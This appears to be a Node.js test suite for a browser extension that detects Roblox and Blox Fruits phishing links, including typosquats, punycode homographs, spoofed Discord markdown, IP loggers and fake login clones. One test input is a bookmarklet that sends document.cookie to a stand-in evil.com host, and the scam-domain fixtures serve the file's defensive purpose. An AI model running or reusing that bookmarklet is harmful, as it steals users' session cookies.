'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');

const Detector = require('../src/core/detector.js');
const BlacklistSync = require('../src/background/blacklist-sync.js');

const { RISK } = Detector;

// =========================================================================
// 1. Official Roblox & Blox Fruits Links (MUST BE SAFE)
// =========================================================================
test('Official Blox Fruits classic Private Server link -> SAFE + recognizes Blox Fruits + roblox:// appLaunchUrl', () => {
  const res = Detector.analyzeUrl(
    'https://www.roblox.com/games/2753915549/Blox-Fruits?privateServerLinkCode=12345678901234567890'
  );
  assert.equal(res.risk, RISK.SAFE);
  assert.equal(res.isOfficialRoblox, true);
  assert.equal(res.robloxInfo.isPrivateServer, true);
  assert.equal(res.robloxInfo.isBloxFruits, true);
  assert.equal(
    res.robloxInfo.safeJoinUrl,
    'https://www.roblox.com/games/2753915549?privateServerLinkCode=12345678901234567890'
  );
  assert.equal(
    res.robloxInfo.appLaunchUrl,
    'roblox://experiences/start?placeId=2753915549&linkCode=12345678901234567890'
  );
});

test('Official Roblox new Share Server link -> SAFE + Safe Join URL + roblox:// share_links appLaunchUrl', () => {
  const res = Detector.analyzeUrl(
    'https://www.roblox.com/share?code=a1b2c3d4e5f678901234567890abcdef&type=Server&extraTracker=xyz'
  );
  assert.equal(res.risk, RISK.SAFE);
  assert.equal(res.isOfficialRoblox, true);
  assert.equal(res.robloxInfo.isPrivateServer, true);
  assert.equal(
    res.robloxInfo.safeJoinUrl,
    'https://www.roblox.com/share?code=a1b2c3d4e5f678901234567890abcdef&type=Server'
  );
  assert.equal(
    res.robloxInfo.appLaunchUrl,
    'roblox://navigation/share_links?code=a1b2c3d4e5f678901234567890abcdef&type=Server'
  );

  // Malicious code parameter injection must NOT produce an appLaunchUrl
  const badCode = Detector.analyzeUrl('https://www.roblox.com/share?code=abc;evil&type=Server');
  assert.equal(badCode.robloxInfo.appLaunchUrl, null);

  // Forgiving paste: extracts clean URL even when trailing Discord chat text is included
  const pastedChat = Detector.analyzeUrl(
    'https://www.roblox.com/share?code=f52fcaa8f640134cb2f731d36db7ae54&type=Server sv san levi ve tiki'
  );
  assert.equal(pastedChat.risk, RISK.SAFE);
  assert.equal(
    pastedChat.robloxInfo.appLaunchUrl,
    'roblox://navigation/share_links?code=f52fcaa8f640134cb2f731d36db7ae54&type=Server'
  );
});

test('Official Roblox Sea 3 Place ID & Profile link -> SAFE', () => {
  const sea3 = Detector.analyzeUrl('https://web.roblox.com/games/7449423635/Blox-Fruits?privateServerLinkCode=99999999');
  assert.equal(sea3.risk, RISK.SAFE);
  assert.equal(sea3.robloxInfo.isBloxFruits, true);

  const profile = Detector.analyzeUrl('https://www.roblox.com/users/12345678/profile');
  assert.equal(profile.risk, RISK.SAFE);
  assert.equal(profile.robloxInfo.userId, '12345678');
});

// =========================================================================
// 2. Fake Roblox Domains, Typosquatting & Subdomain Spoofing (MUST BE DANGER)
// =========================================================================
test('Fake TLD & Subdomain spoofing -> DANGER', () => {
  const badUrls = [
    'https://www.roblox.com.tg/share?code=abc12345&type=Server',
    'https://www.roblox.com.py/games/2753915549/Blox-Fruits',
    'https://www.roblox.com.evil-domain.xyz/users/12345/profile',
    'https://www-roblox.com/share?code=12345678&type=Server',
    'https://roblox-vip.net/join',
    'https://roblox.gg/server'
  ];

  for (const url of badUrls) {
    const res = Detector.analyzeUrl(url);
    assert.equal(res.risk, RISK.DANGER, `Expected DANGER for ${url}, got ${res.risk}`);
  }
});

test('Lookalike character swaps (capital I -> robiox, r0blox, robl0x, rolbox, robloxx) -> DANGER', () => {
  const lookalikes = [
    'https://www.robIox.com/users/123456/profile',
    'https://www.r0blox.com/share?code=abc12345&type=Server',
    'https://robl0x.com/games/2753915549/Blox-Fruits',
    'https://rolbox.com/login',
    'https://ro-blox.com/share?code=12345678&type=Server',
    'https://www.robloxx.com/home',
    'https://rblx-vip-server.xyz/levi'
  ];

  for (const url of lookalikes) {
    const res = Detector.analyzeUrl(url);
    assert.equal(res.risk, RISK.DANGER, `Expected DANGER for ${url}, got ${res.risk}`);
  }
});

test('Punycode / Cyrillic IDN Homograph attack (rоblоx.com -> xn--rblx-55dc.com) -> DANGER', () => {
  // xn--rblx-55dc decodes to "rоblоx" with two Cyrillic 'о' (U+043E)
  const decoded = Detector.decodeHostnamePunycode('xn--rblx-55dc.com');
  assert.equal(decoded.hasPunycode, true);
  assert.equal(decoded.decoded, 'r\u043ebl\u043ex.com');

  const res = Detector.analyzeUrl('https://xn--rblx-55dc.com/games/2753915549/Blox-Fruits');
  assert.equal(res.risk, RISK.DANGER);
  assert.equal(res.hasPunycode, true);
  assert.ok(res.reasons.some((r) => r.code === 'IDN_HOMOGRAPH'));

  // Raw Cyrillic input also caught via WHATWG URL -> Punycode -> IDN decoder
  const rawCyrillic = Detector.analyzeUrl('https://r\u043ebl\u043ex.com/login');
  assert.equal(rawCyrillic.risk, RISK.DANGER);
  assert.ok(rawCyrillic.reasons.some((r) => r.code === 'IDN_HOMOGRAPH'));
});

test('Userinfo "@" spoofing -> DANGER', () => {
  const res = Detector.analyzeUrl('https://www.roblox.com@evil-phishing.xyz/share?code=12345678&type=Server');
  assert.equal(res.risk, RISK.DANGER);
  assert.ok(res.reasons.some((r) => r.code === 'USERINFO_AT_SPOOF'));
});

// =========================================================================
// 3. Path-based & Free-host Clones (Random domain with Roblox VIP path!)
// =========================================================================
test('Completely random domain with Roblox privateServerLinkCode / Blox Fruits Place ID / share path -> DANGER', () => {
  const pathFakes = [
    'https://totally-random-site.xyz/games/2753915549/Blox-Fruits?privateServerLinkCode=99999',
    'https://super-fast-99.shop/share?code=abcdef123456&type=Server',
    'https://cool-host.net/users/444555666/profile',
    'https://levi-hunt-roblox.vercel.app/join',
    'https://blox-fruits-vip.pages.dev/',
    'http://185.199.108.153/roblox/login'
  ];

  for (const url of pathFakes) {
    const res = Detector.analyzeUrl(url);
    assert.equal(res.risk, RISK.DANGER, `Expected DANGER for ${url}, got ${res.risk}`);
  }
});

// =========================================================================
// 4. Discord Markdown Spoofing, IP Loggers, Bookmarklets, Shorteners
// =========================================================================
test('Discord Markdown Spoofing ([https://www.roblox.com/...](https://evil.xyz)) -> DANGER', () => {
  const res = Detector.analyzeUrl('https://evil-site.xyz/login', {
    visibleText: 'https://www.roblox.com/share?code=12345678&type=Server'
  });
  assert.equal(res.risk, RISK.DANGER);
  assert.equal(res.isMarkdownSpoof, true);
  assert.ok(res.reasons.some((r) => r.code === 'MARKDOWN_SPOOF'));
});

test('IP Loggers -> DANGER + isIpLogger=true', () => {
  const res = Detector.analyzeUrl('https://grabify.link/ABC123');
  assert.equal(res.risk, RISK.DANGER);
  assert.equal(res.isIpLogger, true);
});

test('JavaScript bookmarklet & data:text/html -> DANGER', () => {
  const jsRes = Detector.analyzeUrl('javascript:fetch("https://evil.com?c="+document.cookie)');
  assert.equal(jsRes.risk, RISK.DANGER);

  const dataRes = Detector.analyzeUrl('data:text/html,<h1>Roblox Login</h1>');
  assert.equal(dataRes.risk, RISK.DANGER);
});

test('URL Shorteners -> WARNING + isShortener=true', () => {
  const res = Detector.analyzeUrl('https://bit.ly/3xTestVip', {
    surroundingText: 'Vào server vip săn levi nè ae'
  });
  assert.equal(res.risk, RISK.WARNING);
  assert.equal(res.isShortener, true);
  assert.ok(res.score >= 70);
});

test('Unknown random link inside a VIP Server / Leviathan invite -> WARNING', () => {
  const res = Detector.analyzeUrl('https://mystery-link-2026.shop/room1', {
    surroundingText: 'Ai săn levi vào sv vip mình có thuyền Beast Hunter rồi'
  });
  assert.equal(res.risk, RISK.WARNING);
  assert.ok(res.reasons.some((r) => r.code === 'NON_ROBLOX_LINK_IN_VIP_MESSAGE'));
});

// =========================================================================
// 5. Community Blacklist & Custom Lists + False-Positive Protection
// =========================================================================
test('Community Blacklist O(1) Set catches unknown scam domains & subdomains', () => {
  const communitySet = new Set(['evil-drop-2026.xyz', 'scam-hub.top']);

  const hit1 = Detector.analyzeUrl('https://evil-drop-2026.xyz/join', { communityBlacklist: communitySet });
  assert.equal(hit1.risk, RISK.DANGER);
  assert.equal(hit1.isCommunityBlacklisted, true);

  const hitSub = Detector.analyzeUrl('https://vip.scam-hub.top/room', { communityBlacklist: communitySet });
  assert.equal(hitSub.risk, RISK.DANGER);
  assert.equal(hitSub.isCommunityBlacklisted, true);

  // Even if someone poisoned communitySet with roblox.com, official Roblox MUST remain SAFE!
  communitySet.add('roblox.com');
  const official = Detector.analyzeUrl('https://www.roblox.com/home', { communityBlacklist: communitySet });
  assert.equal(official.risk, RISK.SAFE);
});

test('Legit Blox Fruits Wiki, YouTube, Discord, Google & unrelated blogs are NOT falsely blocked', () => {
  const legitInVipContext = [
    'https://blox-fruits.fandom.com/wiki/Leviathan',
    'https://www.youtube.com/watch?v=dQw4w9WgXcQ',
    'https://discord.com/channels/12345/67890',
    'https://www.google.com/search?q=blox+fruits+leviathan+roblox'
  ];

  for (const url of legitInVipContext) {
    const res = Detector.analyzeUrl(url, {
      surroundingText: 'Xem hướng dẫn săn levi blox fruits server vip'
    });
    assert.notEqual(res.risk, RISK.DANGER, `False positive DANGER on ${url}`);
    assert.notEqual(res.risk, RISK.WARNING, `False positive WARNING on ${url}`);
  }

  // Unrelated domains with words like "robots" or "blocks" must stay NEUTRAL
  const unrelated = Detector.analyzeUrl('https://robots-and-blocks.org/guide');
  assert.equal(unrelated.risk, RISK.NEUTRAL);
});

test('Custom Whitelist & Custom Blacklist behave accurately', () => {
  const blocked = Detector.analyzeUrl('https://my-bad-domain.test/join', {
    customBlacklist: ['my-bad-domain.test']
  });
  assert.equal(blocked.risk, RISK.DANGER);

  const allowed = Detector.analyzeUrl('https://my-trusted-site.test/share?code=12345678&type=Server', {
    customWhitelist: ['my-trusted-site.test']
  });
  assert.equal(allowed.risk, RISK.SAFE);
});

// =========================================================================
// 6. Layer 3 DOM Clone Detector & Utilities
// =========================================================================
test('Layer 3 DOM Clone Detector catches fake Roblox login on random domain', () => {
  const fakeClone = Detector.evaluateDomCloneSignals({
    hostname: 'super-random-99.xyz',
    title: 'Log in to Roblox — Join Blox Fruits Private Server',
    hasPasswordInput: true,
    hasUsernameInput: true,
    bodyTextSample: 'Log in to Roblox. Continue in App. Join Private Server Blox Fruits.',
    referencesRbxCdn: false
  });
  assert.equal(fakeClone.isClone, true);
  assert.ok(fakeClone.score >= 70);

  // Must NEVER trigger on real roblox.com!
  const realRoblox = Detector.evaluateDomCloneSignals({
    hostname: 'www.roblox.com',
    title: 'Log in to Roblox',
    hasPasswordInput: true,
    hasUsernameInput: true,
    bodyTextSample: 'Log in to Roblox Username/Email/Phone Password',
    referencesRbxCdn: true
  });
  assert.equal(realRoblox.isClone, false);

  // Must NOT trigger on unrelated normal login pages (e.g. random banking/forum site)
  const normalLogin = Detector.evaluateDomCloneSignals({
    hostname: 'forum.example.org',
    title: 'Sign in to Example Forum',
    hasPasswordInput: true,
    hasUsernameInput: true,
    bodyTextSample: 'Welcome back! Enter your email and password to sign in.',
    referencesRbxCdn: false
  });
  assert.equal(normalLogin.isClone, false);
});

test('Defang URL & Safe Username URL builder', () => {
  assert.equal(
    Detector.defangUrl('https://roblox.com.tg/share?code=123'),
    'hxxps://roblox[.]com[.]tg/share?code=123'
  );
  assert.equal(
    Detector.buildSafeUserSearchUrl('@LeviHunter_VN'),
    'https://www.roblox.com/search/users?keyword=LeviHunter_VN'
  );
  assert.equal(Detector.buildSafeUserSearchUrl('bad user!'), null);
});

test('Real-world PicSee branded shorteners (bl0xps.psce.pw) & shorthand VIP/Verify scams -> DANGER at Hop 0', () => {
  const brandedScams = [
    'https://bl0xps.psce.pw/9zsmq7',
    'https://bloxvip.pse.is/abc123',
    'https://roblox-vip.psee.io/xyz',
    'https://rblx-ps.xyz/join',
    'https://bloxlink-verify.xyz/auth',
    'https://rover-verify.net/login'
  ];

  for (const url of brandedScams) {
    const res = Detector.analyzeUrl(url);
    assert.equal(res.risk, RISK.DANGER, `Expected DANGER at Hop 0 for ${url}, got ${res.risk}`);
  }

  // Plain PicSee shortener without branded subdomain -> WARNING + isShortener=true (for safe redirect check)
  const plainPicSee = Detector.analyzeUrl('https://psce.pw/9zsmq7');
  assert.equal(plainPicSee.risk, RISK.WARNING);
  assert.equal(plainPicSee.isShortener, true);
  assert.ok(plainPicSee.reasons.some((r) => r.code === 'EMBED_SPOOF_SHORTENER'));

  // Official Bloxlink & RoVer must NOT be falsely flagged
  assert.notEqual(Detector.analyzeUrl('https://blox.link/').risk, RISK.DANGER);
  assert.notEqual(Detector.analyzeUrl('https://rover.link/').risk, RISK.DANGER);
});

test('Raw Discord Markdown spoof pasted directly into Popup Inspector -> DANGER (not falsely SAFE!)', () => {
  const rawMd = '[https://www.roblox.com/share?code=1499596ed5e7414ab0da041y38b1e&type=Server](https://evil-vip.invalid/9zsmq7)';
  const res = Detector.analyzeUrl(rawMd);
  assert.equal(res.risk, RISK.DANGER);
  assert.equal(res.isMarkdownSpoof, true);
  assert.equal(res.hostname, 'evil-vip.invalid');
});

test('Official /share-links?code=...&type=Server -> SAFE + roblox:// appLaunchUrl', () => {
  const res = Detector.analyzeUrl('https://www.roblox.com/share-links?code=a1b2c3d4e5f678901234567890abcdef&type=Server');
  assert.equal(res.risk, RISK.SAFE);
  assert.equal(res.robloxInfo.isPrivateServer, true);
  assert.equal(
    res.robloxInfo.appLaunchUrl,
    'roblox://navigation/share_links?code=a1b2c3d4e5f678901234567890abcdef&type=Server'
  );
});

test('Fake /share-links?code=...&type=Server on non-Roblox domain -> DANGER', () => {
  const res = Detector.analyzeUrl('https://mystery-join.invalid/share-links?code=abcdef123456&type=Server');
  assert.equal(res.risk, RISK.DANGER);
  assert.ok(res.reasons.some((r) => r.code === 'FAKE_SHARE_SERVER_PATH'));
});

test('BlacklistSync parses JSON array, JSON object, TXT/hosts/adblock feeds and blocks poisoning', () => {
  const fromArray = BlacklistSync.parseFeedText('["bad1.xyz", "roblox.com", "discord.com", "https://bad2.top/login"]', Detector);
  assert.deepEqual(fromArray, ['bad1.xyz', 'bad2.top']);

  const fromObj = BlacklistSync.parseFeedText('{"domains":["phish-a.net","www.roblox.com","phish-b.org"]}', Detector);
  assert.deepEqual(fromObj, ['phish-a.net', 'phish-b.org']);

  const fromTxt = BlacklistSync.parseFeedText('# comment\n0.0.0.0 host-bad.com\n||adblock-bad.xyz^\nfandom.com\n', Detector);
  assert.deepEqual(fromTxt, ['host-bad.com', 'adblock-bad.xyz']);
});

test('Official Zalo Web domains are trusted and never falsely flagged or poisoned', () => {
  const zaloUrls = [
    'https://chat.zalo.me/',
    'https://zalo.me/g/abc12345',
    'https://zalo.vn/'
  ];
  for (const url of zaloUrls) {
    const res = Detector.analyzeUrl(url, {
      surroundingText: 'Vào nhóm săn levi blox fruits server vip'
    });
    assert.equal(res.risk, RISK.NEUTRAL, `Expected NEUTRAL for trusted Zalo URL ${url}, got ${res.risk}`);
  }

  const zaloCloneCheck = Detector.evaluateDomCloneSignals({
    hostname: 'chat.zalo.me',
    title: 'Zalo - Blox Fruits VIP Server',
    hasPasswordInput: true,
    hasUsernameInput: true,
    bodyTextSample: 'Log in to Roblox Join Private Server'
  });
  assert.equal(zaloCloneCheck.isClone, false);

  const sanitized = BlacklistSync.parseFeedText('["zalo.me", "chat.zalo.me", "zalo.vn", "scam-fake.invalid"]', Detector);
  assert.deepEqual(sanitized, ['scam-fake.invalid']);
});
